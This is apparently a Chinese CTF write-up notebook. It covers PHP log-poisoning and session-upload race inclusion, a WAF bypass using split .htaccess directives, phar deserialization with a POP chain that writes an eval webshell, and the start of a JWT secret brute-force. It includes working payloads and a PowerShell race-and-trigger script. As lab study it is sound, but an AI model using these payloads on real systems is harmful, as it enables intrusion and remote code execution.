**<font color="red">普通的传参方式到file里面让系统去执行已经不行了，所以将系统命令执行直接放到系统日志里或许会有奇效。</font>**
<font color="blue">
Linux高频默认目录(<font color="red">目录不是绝对，可以修改</font>)
路径	用途
/etc/passwd	验证 LFI 最经典文件，能读它就证明有文件读取
/var/log/nginx/access.log	nginx 访问日志（本题用的）
/var/log/nginx/error.log	nginx 错误日志
/var/log/apache2/access.log	Apache 访问日志（Debian/Ubuntu）
/var/log/httpd/access.log	Apache 访问日志（CentOS/RHEL）
/var/lib/php/sessions/	PHP 的 session 文件存储目录（session 包含题）
/tmp	临时文件，有时 session 或上传文件在这
/proc/self/cmdline	当前进程的启动命令
/proc/self/environ	当前进程环境变量（也可做日志式注入）
</font>

### 5.解题(巧妙用法)
#### 1.用bp修改useragent(UA)
<font color="red">漏洞原理源于：浏览器对于用户UA的输入是绝对信任的。

##### 1.user-Agent 是请求头里的字段，**客户端发什么，服务器就收什么**。BP 让我能把它从浏览器标识改成任意内容，包括 PHP 代码
##### 2.nginx 写 access.log 只做 "记录"，**不判断是不是代码、不做过滤**，我写的 `<?=system(...)` 被原样存进日志。
##### 3.include(file):include包含了file，我们可以用file=包含/var/log/nginx/access.log我们写入的日志文件,因为浏览器自带了php解析器，会从头到尾将我所写的php代码执行一遍，故而能能让服务器执行我们想要的操作。
</font>

#### 2.先查一下当前工作目录里有什么文件
注：<font color="red">PHP 运行在网站里，它的当前工作目录通常就是**网站根目录**：</font>
![alt text](./images/weekly/image-44.png)

#### 看到有fl0g.php文件
![alt text](./images/weekly/image-45.png)
##### 1.先试一下<?=system('cat fl0g.ph?')>,发现无返回，
##### 2.原因：`cat` 把它**原样输出**，这段含 `<?php` 的文本被发给浏览器，而**浏览器不认识 `<?` 标签，会把整段隐藏**，于是页面看起来什么都没有。
##### 3.故而需要用base64编码：`base64 fl0g.ph?`编码成纯字母数字，无特殊标签正常显示 ，解码即得源码
![alt text](./images/weekly/image-46.png)
##### 4.获得编码后的字符串
![alt text](./images/weekly/image-47.png)
##### 5.将其解码
![alt text](./images/weekly/image-48.png)

### 6.我犯的错
#### 1.获得文件名后要看清<font color="red">:我将fl0g看成flag浪费了很多时间</font>
#### 2.尾缀不能写php会被str-replace换成???
#### 3.不能直接用cat打印，`cat` 把它**原样输出**，这段含 `<?php` 的文本被发给浏览器，而**浏览器不认识 `<?` 标签，会把整段隐藏**，于是页面看起来什么都没有。

#### 7.UA数据工作流程
在 BP 改 UA = <?=system(...)
        │（你能控制）
        
        ▼
nginx 原样写进日志（不检查）
        │
        ▼
include 日志，PHP 遇到 <?...?> 执行
        │
        ▼
输出命令结果（ls 已成功 → fl0g.php index.php）、
### 8
#### 1.扩展写法（省略了，解码）
![alt text](image-99.png)

## 81题
### 1.源码
![alt text](./images/weekly/image-50.png)
#### 一样的解法与80题，
![alt text](./images/weekly/image-49.png)
#### (<font color="red">证明80题可能有其他解法</font>）

##### 1.例如在url让include包含有php代码文件，我尝试一下

## 82题(条件竞争文件包含)
### 1.源码
![alt text](image-1.png)
##### 1.解析
“.”被过滤了则之前的fl0g.ph?与日志包含都不能用了
想到可以用include包含session文件
### 2.session文件介绍
#### 一、Session 文件基础

- **命名**：`sess_<PHPSESSID>`，PHPSESSID 由 Cookie 控制，可自定义
- **无后缀**：路径里没有点，能绕过点过滤
- **路径**：
  - `/tmp/sess_xxx`
  - `/var/lib/php/sessions/sess_xxx`
- **内容**：序列化后的 `$_SESSION` 数据，形如 `变量名|值`

#### 二、用法 1：Session 文件包含（最直接）

**条件**：代码里能把可控数据写进 `$_SESSION`，同时存在 LFI。

最小示例：

```
session_start();
$_SESSION['username'] = $_GET['username'];  // 可控
include($_GET['file']);
```

操作：

1. 让 `username=<?=system('base64 fl0g.ph?');?>`，写进 session
2. include `/tmp/sess_<你的PHPSESSID>`，执行代码

#### 三、用法 2：session.upload_progress 注入（本题用法）

**条件**：没有代码控制点、没有上传表单时，靠 PHP 默认功能 "无中生有"。

- 发 multipart 上传 POST，带字段 `PHP_SESSION_UPLOAD_PROGRESS=代码`
- PHP 自动把代码写进 session 文件
- 因 `cleanup=On`，上传完即清除 → **必须条件竞争**（一边持续上传，一边频繁 include）

#### 四、用法 3：Session 反序列化

**条件**：存储和读取用了不同的序列化引擎（引擎不一致）。

三种引擎：


| 引擎 | 存储格式 |  |
| --- | --- | --- |
| `php` | ` 键名 | 序列化值 `（用竖线分隔） |
| `php_binary` | 长度 + 键名 + 值 |  |
| `php_serialize` | 整体标准序列化 `a:{...}` |  |

> 
> 当写入用 `php_serialize`、读取用 `php` 时，竖线 `|` 的解析差异可注入恶意序列化数据，触发反序列化（配合魔术方法）。

#### 五、三类用法对比


| 用法 | 触发条件 | 是否需要竞争 |
| --- | --- | --- |
| 直接文件包含 | 代码有 `$_SESSION = 可控值` + LFI | 否 |
| upload_progress | 无控制点，靠默认上传功能 | **是**（cleanup=on） |
| 反序列化 | 序列化引擎不一致 | 否 |

#### 六、本题对应

这道 web82 属于**用法 2**：没有上传点、没有 session 赋值点，只能用 `session.upload_progress` 配合条件竞争，把代码写进无后缀的 session 文件再 include。
##### 1.<font color="red">前提`session.upload_progress.enabled = On`（PHP 默认）</font>
##### 2.<font color="red">漏洞主要原因：session可以被include包含,且session无后缀（如.php）</font>
#### 一句话总结

> 
> Session 文件三大用法：**① 可控 session 直接包含、② 用 upload_progress 无中生有注入并竞争、③ 引擎不一致做反序列化**；本题走第二种，核心是 "无后缀绕点过滤 + 竞争抢在清理前执行"。
---


### 3.我自己理解的原理简介
#### 1.我们可以通过在本地构建一个html网页上面那有提交功能，提交的地址指定为我们的靶机，这样html里面包含的数据就传过去了
#### 2.浏览器php解析器工作原理(bug)
##### <font color="red">当 PHP 检测到一个 multipart</font>
**(1. 用 multipart 发一个带文件字段的 POST
2. PHP 一看是 "文件上传"，并且发现请求里有 `PHP_SESSION_UPLOAD_PROGRESS` 字段
3. 就自动把进度数据（含你的代码）写进 session 文件
4. 如果不是 multipart / 没有文件字段，这个机制根本不启动)**

请求里，含有配置指定名字的字段（默认 **`PHP_SESSION_UPLOAD_PROGRESS`**），就会自动：
- 1. 开启 / 创建 session 文件
- 2. 把上传进度信息，连同**这个字段的值**，一起写进 session 文件
- 3.重点.这个字段的值php是照单全收的，就如同UA里面输入，
原本这个字段是用来给本次上传 "起个标识名"，正常可能填 `upload123` 之类。

但 **PHP 不检查这个值的内容，照单全收写进 session**。于是我们把它从普通名字换成 PHP 代码：
```php
<?=system('base64/var/www/html/fl0g.ph?');?>
```
#### 3include(包含的是session文件)
session文件这个路径不是随便写的，它由**「目录」+「文件名」两部分拼出来**，每一部分都有明确来源。

##### 一、整体拼接公式

```
/tmp/   +   sess_   +   ctf123
 │           │           │
 │           │           └ 你 Cookie 里 PHPSESSID 的值
 │           └ PHP 写死的文件名前缀
 └ PHP 配置指定的保存目录
= /tmp/sess_ctf123
```



### 4.流程简介
<font color="blue">

multipart 请求里带 PHP_SESSION_UPLOAD_PROGRESS 字段
        │
        ▼
PHP 识别到（默认开启的功能）
        │
        ▼
自动创建 session，把【字段值】写进去
        │
        ▼
字段值被我们换成代码 → 代码进入 /tmp/sess_ctf123
        │
        ▼
include 这个 session → 代码执行
</font>

### 5.综述攻击流程
#### 1. 打开BP，开Proxy
中intercept on让请求被卡住后，便于我能够修改改请求头、改 body、加 Cookie和发进intruder批量发起请求。
#### 2.在代理面板按ctrl+o打开桌面上的up.html随便提交一个小的文件最好是.txt

![alt text](image-10.png)
![alt text](image-8.png)
#### 3.（POST请求）抓到后新建一个Cookie：PHPSESSION=ctf123
![alt text](image-5.png)
#### 4.新建一个（GET请求）
![alt text](image-7.png)
![alt text](image-4.png)
![alt text](image-5.png)
**再同时设置他们发起请求的次数(null=1000):几乎必中**

#### 5.详解为什么要同时发起(GET)(POST)请求
##### 1.用GET请求读取：可以在url地址栏里拼接file=要包含的文件(符合题目中$GET=($_file))
作用：让题目 `include` 这个 session 文件
##### 2.再用POST请求发起请求：
作用：以 "文件上传" 的形式发给服务器，触发 PHP 的 upload_progress，**把代码写进 session 文件**

3.**<font color="red">POST（写）：不断把代码写进 /tmp/sess_ctf123
GET（读）：不断 include /tmp/sess_ctf123
         ↓
   并发重复，GET 某次撞上代码 → 执行 → 返回 base64 → 解码拿 flag</font>**
##### 4.`ession.upload_progress.enabled=On`靶机是默认 On(开启的话每次post请求都会被清除，所以要竞争性请求)
POST 请求发出去
  │
  ├─ 旁证：/tmp/sess_ctf123 文件存在（include 返回 200 而非 No such file）
  │
  └─ 铁证：竞争时出现 Length 1435、含 upload_progress + base64
            → 如果 POST 没写，永远不会有这条

#### 6.将命中后的base64编码的字符串放到cyberchef进行解码
![alt text](image-9.png)

<--up.html简介![alt text](image-11.png)
![alt text](image-12.png)-->

## Geek
### ezupload
#### 1.源码
![alt text](image-13.png)

#### 2.解析
##### 1.与之前的82题有相似之处
##### 2.先做一下探测
- 建一个.txt文件上传一下，看他的上传规律
返回
![alt text](image-14.png)
| txt 上传成功，能直接访问 | 后端**没拦 txt** |
| --- | --- |
| 访问 URL | `/uploads/文本文档.txt`（`%20` 是空格编码） |
| 上传目录 | **`/uploads/`** |
| 文件名 | **保留原名**（没随机改名） |

所以规律是：上传后的文件在 `http://靶机/uploads/我的文件名`。

- 2.再建一个shell.php上传一句话木马
```text
<?=system('ls');?>查目录
```
 看能否执行
<font color="red">或者说过滤了什么</font>
![alt text](image-15.png)

- 3.再建一个shell.php文件，里面写hello，看php文件能否上传
![alt text](image-16.png)
上传成功，证明WAF不过滤后缀.php
![alt text](image-17.png)
且能访问
- 4.但是我们要执行命令必须要写<?,
先验证一下php能被网站解析，在抓包看WAF
![alt text](image-18.png)
文件能被解析
- 5.抓包
![alt text](image-19.png)
将第26行改为<?php system('ls');?>
看拦截"<"是否与<?=有关
![alt text](image-20.png)

一样：`<?php ... ?>` 也被拦，说明 WAF **拦所有 `<`**，跟标签写法无关。
#### 3.<font color="red">所以不能在文件内容里写任何 PHP 代码。必须换思路：**让 WAF 看到的文件内容，和 PHP 实际保存的内容不一样。**</font>

##### 1.下一步：试 multipart 多字段绕过
原理：在一个上传请求里放**两个同名 file 字段**，如果 WAF 只检第一个、PHP 只存最后一个，就绕了。
multipart 格式允许在一次请求里放**多块数据**。字段名 `name="file"` 出现两次，语法上完全合法：
##### 2.过程：把第一块放 "合法" 的，第二块放 "违禁" 的：
第一块（WAF 检查的）：hello.php，内容 "hello"        ← 没有 <，WAF 放行
第二块（PHP 保存的）：shell.php，内容 <?=system('ls');?>  ← 有 <，但 WAF 没检到
##### 结果：

- WAF 看第一块 → 干净 → **放行**
- PHP 取最后一块 → 保存了 shell.php（含木马）→ **绕过成功**
#### 4.实操
##### 1.开启拦截，先上传一个无危害文件
再将raw中 Raw 里找到文件那部分（`name="file"`），把它**改成两块**：
这样就能发两个.php文件从而绕过
![alt text](image-21.png)
<font color="red">有问题还是被拦截了</font>

##### 2.换思路用.user.ini
###### 1.内容写：auto_prepend_file=hello.txt
![alt text](image-22.png)
现在的 `.user.ini` 内容是 `auto_prepend_file=hello.txt`，意思是 "uploads 目录下所有 .php 文件执行前，先包含 hello.txt"。
但 hello.txt 里要放 PHP 木马（含 `<`）。之前我们只测过 .php 文件含 `<` 被拦，**还没测过 .txt 文件含 `<` 拦不拦**。
新建hello.txt,里面写<?=system('ls');?>
![alt text](image-24.png)
发现被拦
##### 3.换思路，既然不能上传含 `<` 的文件，那让 .user.ini 直接从 POST 请求体读代码。、
改内容：auto_prepend_file=php://input
![alt text](image-25.png)
![alt text](image-26.png)
发现结果还是只有hello没有目录
WAF 不仅拦 `<`，还拦 `auto_prepend_file` 关键词：
.user.ini不行
##### 3.换思路：探测 WAF 到底检测什么
<font color="red">看到Apache</font>
![alt text](image-27.png)

用 PowerShell 在服务器上批量测试，搞清楚 WAF 的检测范围：

| 位置 | WAF 是否拦 |
|---|---|
| 文件内容里的 `<`（0x3C） |  **拦** |
| submit 字段里的 `<` |  不拦 |
| 文件名里的 `<` |  不拦 |
| Content-Disposition 里的 `<` |  不拦 |
| Content-Type 里的 `<` |  不拦 |

**结论：WAF 只检测 `name="file"` 的文件内容部分里的 `<` 字节。**

##### 4.测试各种绕法

| 绕法 | 结果 |
|---|---|
| URL 编码 `%3C?=...%3E` |  绕 WAF，但 PHP 不执行（返回纯文本） |
| HTML 实体 `&lt;?=...&gt;` |  绕 WAF，但 PHP 不执行 |
| Hex 转义 `\x3C?=...\x3E` |  绕 WAF，但 PHP 不执行 |
| Content-Transfer-Encoding: base64 |  绕 WAF，但 PHP 不解码 |
| .htaccess AddType 让 .txt 当 PHP 解析 |  生效，但还是需要 `<` |
| 多字段（两个 name="file"） |  被拦 |
| file/FILE 大小写 |  PHP 不处理大写 FILE |
| auto_prepend_file 各种变形（注释、多空格、Tab） |  全被拦 |

**核心矛盾：WAF 只认 0x3C 这个字节，PHP 也只认 `<?` 标签。编码能绕 WAF，但 PHP 也不执行。**

##### 5.最终解法：反斜杠 + CRLF 续行拆分关键词

**关键思路**：用反斜杠 + CRLF 换行，把 `php_value` 和 `auto_prepend_file` 拆成多行，WAF 检测不到完整关键词，但 Apache 解析 .htaccess 时会把反斜杠+CRLF 当续行，拼成完整指令。

**.htaccess 内容**：
```
php_val\
ue auto_prepend_\
file /flag
```

**原理**：
| 角色 | 看到的内容 |
|---|---|
| **WAF** | 拆成了 `php_val`、`ue auto_prepend_`、`file /flag` 三行，检测不到完整的 `php_value` 和 `auto_prepend_file` 关键词 → **放行** |
| **Apache** | 解析 .htaccess 时，反斜杠 + CRLF 被当续行，拼成完整的 `php_value auto_prepend_file /flag` → **生效** |

**注意**：
- 必须是 **CRLF 换行**（`\r\n`），纯 LF 会 500
- 必须**同时拆 `php_value` 和 `auto_prepend_file`** 两个关键词，只拆一个会被拦

##### 6.验证效果

上传 .htaccess 后，访问 `uploads/shell.php`：

```
SYC{082237df-9a8a-4f98-8df0-59e23f5f1787}
PD9lIHN5c3RlbSgnbHMnKTs/Pg==
```

- 第一行：flag（auto_prepend_file 包含 /flag 输出的）
- 第二行：之前上传的 base64 字符串（shell.php 本身的内容）

##### 7.知识点小结

| 考点 | 要点 |
|---|---|
| WAF 检测范围 | 只检测文件内容里的 `<` 字节（0x3C），不检测文件名、header、其他字段 |
| 反斜杠续行 | Apache .htaccess 支持 `\` + CRLF 续行，拼成完整指令 |
| 关键词拆分 | 把 `php_value`、`auto_prepend_file` 拆成两行，绕 WAF 关键词检测 |
| auto_prepend_file | PHP 在执行脚本前自动包含指定文件，直接输出 /flag 内容 |

<font color="red">**一句话总结**：WAF 拦 `php_value auto_prepend_file` 关键词，用反斜杠+CRLF 把两个关键词都拆开，WAF 看不到完整词就放行，Apache 解析时拼回完整指令生效。</font>

---
# WEEK4
## ez_phar
#### 前景概要需要掌握
##### 1.# PHP 反序列化 速查笔记

## 一、基础概念


| 名词 | 解释 | 最小示例 |
| --- | --- | --- |
| **序列化** `serialize()` | 把对象变成字符串，方便存储 / 传输 | `O:4:"User":1:{s:4:"name";s:3:"abc";}` |
| **反序列化** `unserialize()` | 把字符串还原成对象 | `unserialize('O:4:"User":...')` |
| **POP 链** | 利用魔术方法一步步调用，最终触发危险函数 | `__destruct → __toString → __call → system()` |

---

## 二、必须背下来的魔术方法


| 魔术方法 | 什么时候触发 | 你可以在里面干嘛 |
| --- | --- | --- |
| `__construct()` | 对象**创建时**（new 的时候） | 初始化属性 |
| `__destruct()` | 对象**销毁时**（页面结束 / 没人用时） | 通常是 POP 链的**起点** |
| `__wakeup()` | `unserialize()` **反序列化时**自动调用 | 题目常见的**拦截点**（重置属性） |
| `__toString()` | 对象被**当字符串用**时（echo / 拼接） | 链的中间跳板 |
| `__invoke()` | 对象被**当函数调用**时（`$obj()`） | 链的中间跳板 |
| `__call()` | 调用**不存在的方法**时触发 | 链的中间跳板 |
| `__get()` | 读取**不存在的属性**时触发 | 链的中间跳板 |
| `__set()` | 设置**不存在的属性**时触发 | 通常是 POP 链的**终点**（危险函数在这） |

---

## 三、找 POP 链的步骤

### 第一步：找终点（危险函数在哪）

从代码里找这些函数：

- `system()` / `exec()` / `eval()` / `file_put_contents()`
- 这些函数在哪个魔术方法里，那就是链的终点

### 第二步：往回倒推（怎么调用到终点）

- 终点在 `__set()` 里 → 那就要触发 `__set()`
- 触发 `__set()` 需要给一个不存在的属性赋值 → 找哪里有 `$obj->xxx = ...`
- 那 `xxx` 对应的类的 `__set` 就是上一跳
- 一路倒推，直到找到 `__destruct()`（起点）

### 第三步：构造序列化字符串

按链的顺序，一层一层包对象。

---

## 四、常见绕坑（你之前 ezpop 踩过的）


| 坑 | 怎么解决 |
| --- | --- |
| `__wakeup()` 会重置属性 | 序列化时**声明的属性数 > 实际属性数**（如 `O:1:"B":2:{...}`），绕 `__wakeup` |
| 私有属性 `private $flag` | 序列化时要带 `\x00类名\x00` 前缀，长度要算对 |
| 字符逃逸（`str_replace("admin","hacker")`） | 每个 admin 多 1 字节，用 N 个 admin 填充，`N = len(inject)` |
| 逃逸尾巴覆盖 | 注入字段末尾加 `;}` 关闭对象，让原生尾巴变垃圾 |

---

## 五、phar 反序列化（ez_phar 那道题的考点）

### 原理

phar 文件的**元数据（manifest）**里存着序列化的对象。
当 PHP 用 `phar://` 协议访问这个文件时，会**自动反序列化元数据**。

### 触发条件

只要用了这些函数，且参数可控，就能触发：

- `file_exists()` / `file_get_contents()`
- `getimagesize()` / `filesize()`
- `file()` / `fopen()`
### 为什么用箭头(->)？

因为对象是一个 "东西"，你要从这个东西上**取东西**或者**让它做事**，就用箭头指过去
```text
$cat  ->  name（可以读作cat的名字，->译为“的”）
  ↑       ↑
  对象    从这个对象上取什么
  ```
### 两种用法

**① 取属性（取东西）**

```
$e->driver       // 取 $e 对象的 driver 属性
$e->driver->path // 取 $e 的 driver 对象的 path 属性
```

**② 调方法（让它做事）**

```
$e->driver->save()  // 让 $e 的 driver 对象执行 save() 动作
```

后面带 `()` 的就是 "让它做事"，不带 `()` 的就是 "取东西"。

ps：
```php
$e->driver = new FileDriver();   // 给 $e 的 driver 属性塞一个 FileDriver 对象
$e->driver = new FileDriver();
//  ↑     ↑      ↑
//  对象  属性    给属性赋的值
```
**`$this` 是什么？**

`$this` 是 PHP 里的特殊变量，意思是 **"当前这个对象自己"**。
```text
$this  ->  driver  ->  save()
 │         │          │
 │         │          └─ 调用 save() 方法
 │         └─ 取出 driver 属性
 └─ "当前这个对象"
```
> **`->` 就是 "的"，从一个对象上拿东西、叫它做事。**
---
## 1.分析题目
##### 1.phar.通常指的是php文件的zip压缩包集合，`phar://` 会触发反序列化
<font color="red">但原题目没有给出源码，先看看上传gif文件后有没有什么有用的返回</font>
![alt text](image-28.png)
上传成功，
![alt text](image-29.png)


##### 2.想到
###### 1. 常见的源码泄露方式

做 Web 题时，源码不会直接摆在你面前。但开发者经常**忘删**一些东西，比如：


| 文件名 | 怎么来的 |
| --- | --- |
| `www.zip` / `www.tar.gz` | 打包整个网站准备上传到服务器，忘删了 |
| `backup.zip` / `1.zip` | 备份文件 |
| `.git/` | 用 git 部署网站，没删 .git 目录 |
| `.svn/` | 旧版 SVN 版本控制目录 |
| `.DS_Store` | macOS 自动生成的文件 |
| `index.php.bak` / `index.php~` | 编辑器备份文件 |

**这些都是 "开发者不小心留在服务器上的"，攻击者直接访问就能下载源码。**
###### 2.先一个个访问看
1.<font color="red">访问/www.zip,得到</font>
![alt text](image-30.png)

##### 2.查看有什么（一共三个，读懂源码）
##### 1.上传逻辑(upload.php)
![alt text](image-33.png)

| 行 | 代码 | 解释 |
| --- | --- | --- |
| 2 | `if (isset($_FILES['file']))` | 判断有没有上传文件（表单字段名叫 file） |
| 3 | `file_get_contents(tmp_name)` | 读取上传的临时文件内容 |
| 4 | `substr($content, 0, 3) !== 'GIF'` | **检查前 3 个字节是不是 "GIF"** |
| 5-6 | 输出 "只允许 GIF" 并退出 | 不是 GIF 直接拒绝 |
| 8 | `md5(uniqid()) . '.gif'` | 生成随机文件名：32 位随机字符 + .gif 后缀 |
| 9 | `move_uploaded_file(...)` | 把临时文件移到 uploads/ 目录，用随机名 |
|注意|**注意**：文件**先存进去了**，后面才检查是不是真图。|
| 11 | `getimagesize(...)` | 用 PHP 内置函数检查是不是真图片（读图片尺寸） |  |  |
| 12 | `!$info |  | 尺寸 > 8000` | 如果不是图片，或图片太大 |
| 13 | `usleep(500000)` | **睡 0.5 秒**（500000 微秒 = 0.5 秒） |  |  |
| 14 | `unlink(...)` | 0.5 秒后**删除文件** |  |  |
| 15 | 输出 "不是合法图片，已删除" | 告诉用户被删了 |  |  |
| 17 | 否则输出 "上传成功" | 真图就保留 |  

##### 2.触发点(index.php)
![alt text](image-34.png)

| 行 | 代码 | 解释 |
| --- | --- | --- |
| 2 | `require_once 'class.php'` | **加载 class.php**（Cache 和 FileDriver 类已定义） |
| 4 | `if (isset($_GET['file']))` | 判断 URL 有没有传 file 参数 |
| 5 | `file_get_contents($_GET['file'])` | **读取我们指定的文件** |
| 6 | 成功 / 失败提示 | 只告诉你读没读到，不返回内容 |
| 25 | `glob('uploads/*')` | **列出 uploads 目录所有文件** |
| 27-28 | 循环输出 `<img>` | 把所有文件显示在图库页面 |

<font color="red">

##### 漏洞就在第 5 行：

- 我们传 `file=phar://uploads/xxx.gif`
- `file_get_contents` 看到 `phar://` 前缀
- 自动解析 phar 文件，反序列化里面的 Cache 对象
- 脚本结束 → Cache 销毁 → 触发 `__destruct()` → 写 shell.php
- 27.28.**这行也是关键**：我们可以通过刷新 index.php，从图库页面的 HTML 里**读出 uploads 目录里有哪些文件**，从而发现刚上传的随机文件名。


###### 3.pop链定义(class.php)
![alt text](image-31.png)

| 行 | 代码 | 解释 |
| --- | --- | --- |
| 2 | `class Cache` | 定义一个叫 Cache 的类（缓存） |
| 3 | `public $driver` | 有个公开属性 `$driver`，类型不限制，可以塞任何对象进去 |
| 4 | `__destruct()` | **魔术方法**：对象被销毁时自动执行（脚本结束时自动触发） |
| 5 | `if ($this->driver)` | 如果 driver 属性有值（不为空） |
| 6 | `$this->driver->save()` | 调用 driver 对象的 `save()` 方法 |
| 11 | `class FileDriver` | 文件驱动类（负责写文件） |
| 12 | `public $path` | 要写入的文件路径（我们控制） |
| 13 | `public $data` | 要写入的内容（我们控制） |
| 14 | `function save()` | 保存方法 |
| 15 | `file_put_contents($path, $data)` | **核心：把 data 写入 path 文件** ，file_put_contents("hello.txt", "你好世界");// 在服务器上创建一个 hello.txt，内容是"你好世界"|

**`@` 符号**：忽略这行可能产生的报错（比如路径不存在不提示）。
</font>
##### 4.三个文件关系图(攻击参考图)
```text
upload.php（上传）
  ↓ 存文件到 uploads/随机名.gif
  ↓ 0.5秒后删除

index.php（触发 + 列表）
  ↓ file=phar://uploads/随机名.gif
  ↓ 反序列化 Cache 对象

class.php（POP链）
  ↓ Cache::__destruct()
  ↓ FileDriver::save()
  ↓ file_put_contents("shell.php", "一句话")
  ↓ 写成功！
```
```php
<?php
// 定义题目里的两个类（必须和题目一样）
class Cache { public $driver; }
class FileDriver { public $path; public $data; }

// 构造 POP 链
$e = new Cache();
$e->driver = new FileDriver();
$e->driver->path = "shell.php";
$e->driver->data = base64_decode("PD9waHAgQGV2YWwoJF9QT1NUWydjbWQnXSk7Pz4=");

// 伪装成 GIF 的头部（43字节完整合法GIF）
$gif = hex2bin("47494638396101000100800000000000ffffff21f90401000000002c00000000010001000002024401003b");
$stub = $gif . "<?php __HALT_COMPILER(); ?>";

// 生成 phar
$tmp = "C:/Users/j/Desktop/p.phar";
@unlink($tmp);
$p = new Phar($tmp);
$p->setStub($stub);
$p->setMetadata($e);
$p["a.txt"] = "x";
$p = null;

echo "done\n";
```
### 2.将构造好的脚本在vs上运行，新建一个powershell终端
#### 1.一步步来失败
先上传图片
![alt text](image-35.png)
再找新文件，再触发请求
![alt text](image-37.png)
上传 → 不停扫描找新文件 → 找到后停 → 再发请求触发 phar:// → 再检查 shell.ph
问题：**找到文件到触发之间有时间差**。等我发触发请求时，文件已经被删了（0.5 秒窗口太短）。






#### 2.一键
上传 → 不停扫描
         ↓
    一发现新文件！
         ↓
    立刻在同一个瞬间触发 phar://  ← 关键！
         ↓
    才跳出循环
```powershell
$base = "http://80-2671a5c8-811d-4d94-b726-da4dbc5adfd0.challenge.ctfplus.cn"
$bytes = [IO.File]::ReadAllBytes("C:\Users\j\Desktop\payload.gif")

# 获取旧文件列表
$oldHtml = (Invoke-WebRequest -Uri "$base/index.php" -UseBasicParsing).Content
$oldFiles = @()
[regex]::Matches($oldHtml, 'uploads/([a-f0-9]+)\.gif') | ForEach-Object { $oldFiles += $_.Groups[1].Value }
Write-Host "旧文件: $($oldFiles -join ', ')"

# 后台启动上传任务
$uploadJob = Start-Job -ScriptBlock {
    param($b, $base)
    $boundary = "----WB" + [System.Guid]::NewGuid().ToString("N").Substring(0,16)
    $LF = "`r`n"
    $h = [System.Text.Encoding]::ASCII.GetBytes("--$boundary$LF" + "Content-Disposition: form-data; name=`"file`"; filename=`"s.gif`"$LF" + "Content-Type: image/gif$LF$LF")
    $f = [System.Text.Encoding]::ASCII.GetBytes("$LF--$boundary--$LF")
    $ms = New-Object System.IO.MemoryStream
    $ms.Write($h,0,$h.Length)
    $ms.Write($b,0,$b.Length)
    $ms.Write($f,0,$f.Length)
    $r = Invoke-WebRequest -Uri "$base/upload.php" -Method Post -ContentType "multipart/form-data; boundary=$boundary" -Body $ms.ToArray() -UseBasicParsing -TimeoutSec 10
    return $r.Content
} -ArgumentList $bytes, $base

# 前台疯狂刷新，一发现新文件就立刻触发！
$success = $false
for ($i = 0; $i -lt 50; $i++) {
    try {
        $html = (Invoke-WebRequest -Uri "$base/index.php" -UseBasicParsing -TimeoutSec 5).Content
        $ms2 = [regex]::Matches($html, 'uploads/([a-f0-9]+)\.gif')
        foreach ($m in $ms2) {
            $name = $m.Groups[1].Value
            if ($oldFiles -notcontains $name) {
                Write-Host "[$i] 发现新文件: $name，立刻触发！"
                
                # 一发现就立刻触发 phar://
                try {
                    $trig = Invoke-WebRequest -Uri "$base/index.php?file=phar://uploads/$name.gif/x" -UseBasicParsing -TimeoutSec 5
                    Write-Host "触发结果: $($trig.Content)"
                } catch {
                    Write-Host "触发报错: $($_.Exception.Message)"
                }
                
                $success = $true
                break
            }
        }
        if ($success) { break }
    } catch {}
    Start-Sleep -Milliseconds 10
}

Write-Host "上传返回: $(Receive-Job $uploadJob)"
Remove-Job $uploadJob -Force

Start-Sleep -Milliseconds 500

# 检查 shell.php
Write-Host "`n=== 检查 shell.php ==="
try {
    $sh = Invoke-WebRequest -Uri "$base/shell.php" -Method Post -Body "cmd=system('cat /flag');echo END;" -UseBasicParsing -TimeoutSec 10
    Write-Host "flag 拿到"
    Write-Host $sh.Content
} catch {
    Write-Host " shell.php 还没好，多跑几次这个脚本"
}
```
![alt text](image-36.png)

---
## 大蒜哥
### 1.点开后，发现是登陆界面，没有有效信息，先用bp抓包看一下
##### 1.打开bp，抓包
![alt text](image-44.png)
![alt text](image-45.png)
![alt text](image-46.png)
**从中我们可以看到，自己的token和身份（游客）**
##### token字段应该是base64加密的密文字段，先解密看看里面有什么
![alt text](image-47.png)
### 2.JWT(bp插件)
因为身份绑定在 token 的 `uid` 上、而 token 的完整性由 HS256 密钥保护，所以要提权必须先拿到这把密钥，再用它重签 ——JWT Editor 只能让 "重签" 这件事不出错，且更简单。
![alt text](image-48.png)
##### 1.因为首页有出现u=1，所以将我的uid换成1
<font color="red">因为 `uid` 从 2333 起顺序自增，说明 1~2332 是**预置账号**，1 号是最早建的，也就是站主。加首页那行 `#001`，指向同一个数。

这一步是**假设**，所以它必须被验证 —— 验证点就在后面的 `GET /api/vault`：只有返回 `"mode":"owner"` 才算猜对；返回 visitor 就得换数（2、3…）。
</font>

##### 2.改后返回401，证明："改数据不重签" 被打回
![alt text](image-49.png)
##### 2.将JWT中改好的
```
eyJ1c2VybmFtZSI6IjEyMzQ1IiwidWlkIjoxLCJpYXQiOjE3OTQ2NTI4NzMsImV4cCI6MTc5NDY2MDA3MywiaXNzIjoiZ2FybGljLXByaXZhdGUtc2VydmVyIn0
```
复制到
![alt text](image-50.png)
## JWT 的三段是硬性格式

```
header . payload . signature
  ↓        ↓         ↓
算法      数据      签名
```
- `uid` → 我是谁（**服务端真正查库用的就是这个**）
- `exp` → 什么时候过期
- `iss` → 谁签发的

而这一段是**明文 base64，不是加密**：任何人都能读、能改。所以 JWT 的安全性**完全压在第 3 段的签名上**—— 签名证明了 "这段数据没被人动过"。

<font color="red">也就是说：第 2 段负责 "声明我是谁"，第 3 段负责 "证明这个声明是真的"。两个一起才成立。
后面要做的就是把这两条串起来：**改第 2 段的 uid=1（声明成管理员）+ 用爆出来的密钥补上合法第 3 段（证明它是真的）**—— 两者齐了，服务端才认。</font>
清除一下签名，看看服务器端会不会校验
![alt text](image-51.png)
| 测试 | 构造 | 结果 |
| --- | --- | --- |
| A | 改 `uid=1`，**保留原签名** | 401 |
| B | `alg:none`，**签名清空** | 401 对 |

由此**排除**两条便宜的路：

1. **"服务端不验签"** → 排除。否则 A 会直接 200 owner，根本不用爆密钥；
2. **"算法可降级到 none"** → 排除。服务端有算法白名单。

**最后只剩一条**：

<font color="red">必须用**服务端那把真实密钥**，按 HS256 算出正确签名。</font>
先下载一个常见弱密钥字典
```powershell
1.先 $token = '<粘贴 /api/login 返回的原始 token，uid 是 2333 那条，不是改过的>'

2.再 Invoke-WebRequest -Uri 'https://raw.githubusercontent.com/wallarm/jwt-secrets/master/jwt.secrets.list' -OutFile "$env:TEMP\jwt.secrets.list"
$parts = $token.Split('.')
$data  = "$($parts[0]).$($parts[1])"
$sig   = $parts[2]
